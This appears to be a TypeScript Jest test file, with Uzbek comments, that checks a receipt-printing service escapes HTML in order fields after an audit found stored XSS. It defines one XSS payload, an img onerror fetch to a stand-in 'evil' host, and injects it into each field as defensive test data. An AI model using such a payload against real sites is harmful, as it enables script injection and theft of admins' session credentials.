import { Where_deliver } from 'src/common/enums';
import { PrinterService, escapeHtml } from './printer.service';

/**
 * CHEK HTML'IDA FOYDALANUVCHI MATNI KOD BO'LIB ISHLAMASLIGI KERAK.
 *
 * ⚠️ 2026-12-03 audit (integrations-2): chek HTML'i klientda sayt manzilidagi
 * oynaga `document.write` qilinadi. Do'kon izohga `<img onerror=...>` yozsa,
 * admin chop etganda kod admin brauzerida ishga tushib, kirish kalitini
 * o'g'irlardi.
 */

const PAYLOAD = '<img src=x onerror="fetch(\'//evil\')">';

function makeSvc(order: Record<string, unknown>) {
  const qb: Record<string, jest.Mock> = {};
  for (const m of ['leftJoinAndSelect', 'where']) qb[m] = jest.fn(() => qb);
  qb.getMany = jest.fn().mockResolvedValue([order]);
  const svc = new PrinterService({
    createQueryBuilder: jest.fn(() => qb),
  } as never);
  return svc;
}

describe('generateReceiptHtml() — XSS', () => {
  it("izoh, mijoz, do'kon, operator va mahsulot nomidagi HTML zararsizlantiriladi", async () => {
    const svc = makeSvc({
      id: 'o-1',
      order_number: 7,
      total_price: 100000,
      created_at: '1700000000000',
      where_deliver: Where_deliver.ADDRESS,
      qr_code_token: '',
      comment: PAYLOAD,
      operator: PAYLOAD,
      customer: {
        name: PAYLOAD,
        phone_number: PAYLOAD,
        address: PAYLOAD,
        district: { name: PAYLOAD, assignedToRegion: { name: PAYLOAD } },
      },
      market: { name: PAYLOAD },
      items: [{ quantity: 1, product: { name: PAYLOAD } }],
    });

    const res = (await svc.generateReceiptHtml({
      orderIds: ['o-1'],
    } as never)) as { html: string };

    expect(res.html).not.toContain('<img src=x');
    expect(res.html).not.toContain('onerror="');
    expect(res.html).toContain('&lt;img src=x onerror=&quot;');
  });
});

describe('escapeHtml', () => {
  it('barcha HTML maxsus belgilarini almashtiradi', () => {
    expect(escapeHtml(`<a href="x">'&'</a>`)).toBe(
      '&lt;a href=&quot;x&quot;&gt;&#39;&amp;&#39;&lt;/a&gt;',
    );
  });
  it("null/undefined bo'sh satr bo'ladi", () => {
    expect(escapeHtml(null)).toBe('');
    expect(escapeHtml(undefined)).toBe('');
  });
});
